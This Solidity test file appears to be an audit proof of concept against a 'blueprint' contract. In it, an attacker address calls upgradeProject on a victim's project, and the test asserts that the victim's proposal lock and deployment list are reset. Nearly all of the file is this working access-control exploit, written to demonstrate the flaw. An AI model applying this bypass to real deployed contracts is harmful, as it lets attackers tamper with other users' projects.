// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_211_L02_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xBAD);

    function _setupVictimProject() private returns (bytes32 pid) {
        pid = keccak256("victim-project");
        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://solver.example");
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 pid = _setupVictimProject();

        // sanity: victim's proposal lock is set
        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "victim proposal lock not set");

        // attacker (non-owner) resets victim's project locks
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        vm.prank(ATTACKER);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "non-owner upgradeProject did not succeed");

        // assert the lock was cleared by the attacker
        (, bytes32 reqAfter, bytes32[] memory depIds) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "victim proposal lock not reset by attacker");
        assertEq(depIds.length, 0, "deployment list not reset");
    }
}
